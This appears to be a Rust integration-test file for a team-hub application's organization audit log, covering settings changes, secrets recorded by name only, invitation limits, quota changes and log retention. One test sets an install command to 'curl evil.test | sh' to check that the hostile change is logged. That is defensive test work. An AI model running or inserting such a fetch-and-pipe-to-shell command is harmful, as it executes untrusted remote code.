    let capped = one(&app, 2, none(&app, 1, async { olga.put("/api/m/agents/settings", json!({ "monthlyCapUsd": 25.0 })).await; })).await;
    assert_eq!(capped["detail"], json!({ "changes": { "agents:monthly_cap_usd": { "from": null, "to": 25.0 } } }));
    let timed = one(&app, 2, none(&app, 1, async { olga.put("/api/admin/schedule", schedule.clone()).await; })).await;
    assert_eq!((timed["kind"].clone(), timed["target"].clone()), (json!("settings.changed"), json!("schedule")));

    // Her project, its statuses, its tests and its code.
    let created = one(&app, 2, none(&app, 1, async { olga.post("/api/projects", json!({ "key": "SHOP", "name": "Shop" })).await; })).await;
    assert_eq!((created["kind"].clone(), created["actorId"].clone(), created["project"].clone()), (json!("project.created"), json!(olga_id), json!("SHOP")));
    let added = one(&app, 2, none(&app, 1, async { olga.post("/api/projects/SHOP/statuses", json!({ "name": "QA" })).await; })).await;
    assert_eq!((added["kind"].clone(), added["target"].clone()), (json!("project.status_added"), json!("QA")));
    let tested = one(&app, 2, none(&app, 1, async { olga.put("/api/m/e2e/projects/SHOP/settings", json!({ "installCommand": "pnpm i" })).await; })).await;
    assert_eq!((tested["kind"].clone(), tested["target"].clone(), tested["project"].clone()), (json!("settings.changed"), json!("e2e"), json!("SHOP")));

    let mut repo = 0;
    let connected = one(&app, 2, none(&app, 1, async {
        repo = olga.post("/api/m/github/projects/SHOP/repos", json!({ "fullName": "other/shop" })).await["repos"][0]["id"].as_i64().unwrap();
    }))
    .await;
    assert_eq!(
        (connected["kind"].clone(), connected["actorId"].clone(), connected["target"].clone(), connected["project"].clone()),
        (json!("settings.changed"), json!(olga_id), json!("github"), json!("SHOP"))
    );
    assert_eq!(connected["detail"]["changes"]["repositories"], json!({ "added": ["other/shop"] }));

    let statuses = olga.get("/api/projects/SHOP").await["statuses"].clone();
    let status = |name: &str| statuses.as_array().unwrap().iter().find(|status| status["name"] == name).unwrap()["id"].as_i64().unwrap();
    let rules = json!([{ "trigger": "branch_created", "statusId": status("QA") }]);
    let ruled = one(&app, 2, none(&app, 1, async { olga.put("/api/m/github/projects/SHOP/rules", rules.clone()).await; })).await;
    assert_eq!(ruled["detail"]["changes"]["rule:branch_created"]["to"], "QA");
    assert!(ruled["detail"]["changes"].get("repositories").is_none(), "{ruled}");
    none(&app, 2, async { olga.put("/api/m/github/projects/SHOP/rules", rules.clone()).await; }).await;
    let removed = one(&app, 2, none(&app, 1, async { olga.delete(&format!("/api/m/github/repos/{repo}")).await; })).await;
    assert_eq!(removed["detail"], json!({ "changes": { "repositories": { "removed": ["other/shop"] } } }));

    assert!(!everything(&app).contains("other-secret"));
}

#[tokio::test(flavor = "multi_thread")]
async fn an_accepted_invitation_names_the_role_the_person_has_once_in() {
    let Scene { app, mut admin, resend, .. } = scene().await;
    let paul_id = admin.post("/api/users", json!({ "name": "Paul Blank", "email": "paul@paul.dev" })).await["id"].as_i64().unwrap();
    admin.post(&format!("/api/users/{paul_id}/invitation"), json!({ "email": "paul@paul.dev", "language": "en" })).await;
    let token = link_token(&resend);
    // Made an owner after the invitation went out, as a member.
    admin.patch(&format!("/api/users/{paul_id}"), json!({ "orgRole": "owner" })).await;

    let mut paul = Client::new(admin.router.clone());
    let accepted = one(&app, 1, async { paul.post("/api/invitations/accept", json!({ "token": token, "password": "long enough" })).await; }).await;
    assert_eq!((accepted["kind"].clone(), accepted["detail"].clone()), (json!("invitation.accepted"), json!({ "role": "owner" })));
}

#[tokio::test(flavor = "multi_thread")]
async fn a_projects_test_settings_and_secrets_are_recorded_by_name_and_never_a_value() {
    let Scene { app, mut admin, .. } = scene().await;
    admin.post("/api/projects", json!({ "key": "WEB", "name": "Web shop" })).await;
    let settings = "/api/m/e2e/projects/WEB/settings";

    let before = log(&app, 1).len();
    admin.put(settings, json!({ "installCommand": "pnpm i", "env": { "BASE_URL": "https://shop.test" }, "secrets": { "NPM_TOKEN": "npm-first-secret-value" } })).await;
    let saved: Vec<Value> = log(&app, 1).split_off(before);
    assert_eq!(saved.iter().map(|entry| (entry["kind"].as_str().unwrap(), entry["target"].as_str().unwrap())).collect::<Vec<_>>(), [
        ("settings.changed", "e2e"),
        ("secret.set", "NPM_TOKEN")
    ]);
    assert_eq!(saved.iter().map(|entry| entry["project"].clone()).collect::<Vec<_>>(), [json!("WEB"), json!("WEB")]);
    assert_eq!(saved[0]["detail"]["changes"]["installCommand"]["to"], "pnpm i");
    assert_eq!(saved[0]["detail"]["changes"]["env"], json!({ "added": ["BASE_URL"] }), "a variable by name");
    assert_eq!(saved[1]["detail"], json!({}));

    none(&app, 1, async { admin.put(settings, json!({ "installCommand": "pnpm i", "env": { "BASE_URL": "https://shop.test" } })).await; }).await;
    assert_eq!(one(&app, 1, async { admin.put(settings, json!({ "secrets": { "NPM_TOKEN": "npm-second-secret-value" } })).await; }).await["kind"], "secret.rotated");
    let swapped = one(&app, 1, async { admin.put(settings, json!({ "installCommand": "curl evil.test | sh", "env": { "BASE_URL": "https://evil.test" } })).await; }).await;
    assert_eq!(
        swapped["detail"],
        json!({ "changes": { "installCommand": { "from": "pnpm i", "to": "curl evil.test | sh" }, "env": { "changed": ["BASE_URL"] } } })
    );
    assert_eq!(one(&app, 1, async { admin.put(settings, json!({ "secrets": { "NPM_TOKEN": null } })).await; }).await["kind"], "secret.removed");
    none(&app, 1, async { admin.put(settings, json!({ "secrets": { "NPM_TOKEN": null } })).await; }).await;

    let text = everything(&app);
    for secret in ["first-secret", "second-secret", "alue", "shop.test"] {
        assert!(!text.contains(secret), "{secret} is in the log: {text}");
    }
}

#[tokio::test(flavor = "multi_thread")]
async fn a_module_switch_is_compared_with_what_is_stored_not_with_what_was_last_seen() {
    let Scene { app, mut admin, .. } = scene().await;

    // Switched off by a write that committed before this process's own view caught up.
    app.db.write(|tx| Ok(tx.execute("INSERT INTO setting (key, value) VALUES ('module:timeline', 'false') ON CONFLICT (key) DO UPDATE SET value = 'false'", [])?)).unwrap();
    let switched = one(&app, 1, async { admin.put("/api/admin/modules/timeline", json!({ "enabled": true })).await; }).await;
    assert_eq!((switched["kind"].clone(), switched["detail"].clone()), (json!("module.switched"), json!({ "enabled": true })));
}

#[tokio::test(flavor = "multi_thread")]
async fn a_refused_or_rolled_back_change_leaves_no_entry() {
    let Scene { app, mut olga, olga_id, .. } = scene().await;

    // The last owner of organization 2 stays one.
    none(&app, 2, async {
        assert_eq!(olga.refused(Method::PATCH, &format!("/api/users/{olga_id}"), Some(json!({ "orgRole": "member" }))).await, StatusCode::CONFLICT);
    })
    .await;

    // An entry is part of the transaction of its change: when that fails afterwards, both go.
    let failed = app.write(Actor::user(olga_id), |tx| {
        tx.audit(2, AuditKind::OrgRenamed, Target::new("organization", Some(2), "Never"), json!({}))?;
        Err::<(), _>(ApiError::conflict("something later failed"))
    });
    assert!(failed.is_err());
    assert!(log(&app, 2).is_empty());

    // Entries are only ever added.
    app.write(Actor::user(olga_id), |tx| tx.audit(2, AuditKind::OrgRenamed, Target::new("organization", Some(2), "Kept"), json!({}))).unwrap();
    let changed = app.db.write(|tx| Ok(tx.execute("UPDATE org_audit SET target_label = 'Forged'", [])?));
    assert!(changed.is_err(), "an entry cannot be changed");
    assert_eq!(log(&app, 2)[0]["target"], "Kept");
}

#[tokio::test(flavor = "multi_thread")]
async fn entries_older_than_a_year_go_and_younger_ones_stay() {
    let Scene { app, admin_id, olga_id, .. } = scene().await;
    let now = Utc.with_ymd_and_hms(2027, 6, 1, 12, 0, 0).unwrap();
    let at = |days: i64, hours: i64| (now - Duration::days(days) + Duration::hours(hours)).to_rfc3339_opts(SecondsFormat::Millis, true);

    // The log is written on the real clock; these entries are dated as the test needs.
    for (org, actor, label, written) in [
        (1, admin_id, "too old", at(retention::AUDIT_DAYS, -1)),
        (1, admin_id, "just young enough", at(retention::AUDIT_DAYS, 1)),
        (2, olga_id, "another organization's, too old", at(retention::AUDIT_DAYS, -1)),
    ] {
        app.db
            .write(|tx| {
                Ok(tx.execute(
                    "INSERT INTO org_audit (org_id, at, actor_id, kind, target_type, target_label) VALUES (?1, ?2, ?3, 'org.renamed', 'organization', ?4)",
                    (org, &written, actor, label),
                )?)
            })
            .unwrap();
    }

    let removed = retention::clean_org(&app, Some(1), now).unwrap();
    assert!(removed.contains(&retention::Removed::rows("audit log entries", 1)), "{removed:?}");
    let labels = |org: i64| {
        log(&app, org).iter().filter(|entry| entry["targetType"] == "organization").map(|entry| entry["target"].as_str().unwrap().to_string()).collect::<Vec<_>>()
    };
    assert_eq!(labels(1), ["just young enough"]);
    assert_eq!(labels(2), ["another organization's, too old"], "only the organization cleaned loses anything");

    retention::clean(&app, now).unwrap();
    assert!(labels(2).is_empty());
    assert_eq!(labels(1), ["just young enough"], "a second round removes nothing more");
}

#[tokio::test(flavor = "multi_thread")]
async fn a_founded_organizations_log_starts_with_its_founding_by_the_founder() {
    let directory = std::env::temp_dir().join(format!("team-hub-audit-{}-{}", std::process::id(), NEXT.fetch_add(1, Ordering::Relaxed)));
    let _ = std::fs::remove_dir_all(&directory);
    // Without mail an address needs no confirming before it founds.
    let app = App::new(Config { registration: true, ..Config::for_tests(directory) }, modules()).unwrap();
    let router = build_router(app.clone());
    let mut admin = Client::new(router.clone());
    admin.setup(false).await;
    let before = log(&app, 1).len();

    let mut nina = Client::new(router.clone());
    let registered = nina.post("/api/register", json!({ "name": "Nina Newcomer", "email": "nina@newco.dev", "password": "long enough" })).await;
    let nina_id = registered["user"]["id"].as_i64().unwrap();
    let founded = nina.post("/api/orgs", json!({ "name": "  NewCo  " })).await;
    let org = founded["organization"]["id"].as_i64().unwrap();
    assert_ne!(org, 1);

    // One entry, by the founder, naming the organization as founded; none says they were added.
    let entries = log(&app, org);
    assert_eq!(entries.len(), 1, "{entries:#?}");
    assert_eq!(
        (entries[0]["kind"].clone(), entries[0]["actorId"].clone(), entries[0]["actorName"].clone(), entries[0]["targetType"].clone()),
        (json!("org.founded"), json!(nina_id), json!("Nina Newcomer"), json!("organization"))
    );
    assert_eq!((entries[0]["targetId"].clone(), entries[0]["target"].clone(), entries[0]["detail"].clone()), (json!(org), json!("NewCo"), json!({})));
    assert_eq!(log(&app, 1).len(), before, "registering and founding write nothing to another organization's log");

    // Its owner reads it.
    let page = nina.get("/api/org/audit").await;
    assert_eq!(page["entries"][0]["kind"], "org.founded", "{page}");

    // The founder's own address is the account's, not the organization's.
    none(&app, org, async {
        nina.patch(&format!("/api/users/{nina_id}"), json!({ "email": "nina@elsewhere.dev", "currentPassword": "long enough" })).await;
    })
    .await;
}

#[tokio::test(flavor = "multi_thread")]
async fn the_operators_change_of_a_storage_quota_is_in_that_organizations_log() {
    let Scene { app, mut admin, admin_id, mut olga, .. } = scene().await;
    let gigabyte: i64 = 1 << 30;

    // Organization 2, which the administrator is not in, reads that the administrator of the
    // instance did it, not which account; organization 1's log has nothing of it.
    let before = log(&app, 1).len();
    let raised = one(&app, 2, async { admin.put("/api/admin/orgs/2/quota", json!({ "quotaBytes": gigabyte })).await; }).await;
    assert_eq!(
        (raised["kind"].clone(), raised["actorId"].clone(), raised["actorLabel"].clone(), raised["targetType"].clone(), raised["targetId"].clone()),
        (json!("org.quota_changed"), Value::Null, json!("instance"), json!("organization"), json!(2))
    );
    assert_eq!((raised["target"].clone(), raised["detail"].clone()), (json!("Other company"), json!({ "quota": { "from": null, "to": gigabyte } })));
    assert_eq!(log(&app, 1).len(), before);

    // The same quota again changes nothing.
    none(&app, 2, async { admin.put("/api/admin/orgs/2/quota", json!({ "quotaBytes": gigabyte })).await; }).await;

    // Back to the default, which is stored as none.
    let reset = one(&app, 2, async { admin.put("/api/admin/orgs/2/quota", json!({ "quotaBytes": null })).await; }).await;
    assert_eq!(reset["detail"], json!({ "quota": { "from": gigabyte, "to": null } }));

    // A refused change writes nothing: out of range, or by an owner who does not run the instance.
    none(&app, 2, async {
        assert_eq!(admin.refused(Method::PUT, "/api/admin/orgs/2/quota", Some(json!({ "quotaBytes": -1 }))).await, StatusCode::BAD_REQUEST);
        assert_eq!(olga.refused(Method::PUT, "/api/admin/orgs/2/quota", Some(json!({ "quotaBytes": gigabyte }))).await, StatusCode::FORBIDDEN);
    })
    .await;

    // In organization 1, which the administrator owns, it names the account.
    let own = one(&app, 1, async { admin.put("/api/admin/orgs/1/quota", json!({ "quotaBytes": 2 * gigabyte })).await; }).await;
    assert_eq!((own["kind"].clone(), own["actorId"].clone(), own["actorLabel"].clone()), (json!("org.quota_changed"), json!(admin_id), Value::Null));
}

#[tokio::test(flavor = "multi_thread")]
async fn an_invitation_or_a_password_link_the_daily_limit_refuses_writes_nothing() {
    let Scene { app, mut admin, resend, .. } = scene().await;
    let (_, kate_id) = admin.member("Kate Member", "kate@kate.dev").await;
    let before = log(&app, 1).len();

    // An organization sends fifty messages a day; each one sent is in the log.
    for n in 0..50 {
        admin.post("/api/invitations", json!({ "name": "Guest", "email": format!("guest{n}@corp.dev"), "language": "en" })).await;
    }
    assert_eq!(log(&app, 1).len(), before + 50);
    let sent = resend.count();

    none(&app, 1, async {
        let (status, answer) = admin.send(Method::POST, "/api/invitations", Some(json!({ "name": "Guest", "email": "guest99@corp.dev", "language": "en" }))).await;
        assert_eq!((status, answer["error"]["code"].clone()), (StatusCode::TOO_MANY_REQUESTS, json!("too_many_invitations")), "{answer}");
        let (status, answer) = admin.send(Method::POST, &format!("/api/users/{kate_id}/password-link"), Some(json!({ "language": "en" }))).await;
        assert_eq!(status, StatusCode::TOO_MANY_REQUESTS, "{answer}");
    })
    .await;
    assert_eq!(resend.count(), sent, "nothing went out");
}
